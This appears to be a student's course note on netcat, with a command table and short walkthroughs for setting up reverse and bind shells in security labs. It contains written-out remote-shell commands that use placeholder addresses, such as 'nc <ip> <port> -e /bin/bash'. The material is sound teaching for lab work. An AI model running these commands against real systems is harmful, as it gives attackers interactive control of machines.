# netcat

[Netcat](https://en.wikipedia.org/wiki/Netcat) (`nc`, or the nmap-project variant `ncat`) is described in lecture as a **"swiss army" network tool** — a minimal way to open or connect to a raw TCP/UDP socket and see what's there.

> [!WARNING]
> **Placeholders only**
> Examples below use `<ip>`, `<target-ip>`, `<jump-host-ip>`, and `<port>` in place of real addresses, matching the convention used throughout [[Lab 01 - Linux Command Line and Living off the Land]] and [[Lab 03 - Web App, SQL Injection and Reverse Shell]].

## Quick reference

| Command | Effect |
|---|---|
| `nc <ip> <port>` | Connect to a remote host/port and see what's there |
| `nc -lvnp <port>` | Listen on a port (verbose, numeric, don't resolve DNS) |
| `nc <ip> <port> -e /bin/bash` | Connect out and hand the far end an interactive shell (`ncat`/nmap's `nc` supports `-e`; plain OpenBSD `nc` does not) |

## Setting up a [[Reverse Shell]]

Basic pattern: a listener waits, and the target dials out to it, handing over a shell.

```bash
# on the listener side:
nc -lvnp <port>

# on the target:
nc <ip> <port> -e /bin/bash
```

## Bind shell — when a reverse shell won't reach you

If the target's outbound traffic is firewalled to a small set of ports, a reverse-shell connection can silently time out. The fix is to flip the direction: the target listens instead, and you connect **to** it:

```bash
# on the TARGET (victim listens, shell attached here):
ncat -lvnp <port> -e /bin/bash

# on the JUMP HOST / attacker (connects in, plain):
ncat <target-ip> <port>
```

`-e /bin/bash` always goes on whichever side is actually running the shell. See [[Lab 01 - Linux Command Line and Living off the Land]] for the full reverse-vs-bind-shell walkthrough, including why the reverse direction failed there (an outbound firewall only permitting port 22).

## See also

- [[Reverse Shell]] · [[Jump Host]] · [[How to Set Up a Reverse or Bind Shell]]
- [[nmap]]
- Labs: [[Lab 01 - Linux Command Line and Living off the Land]] · [[Lab 03 - Web App, SQL Injection and Reverse Shell]]
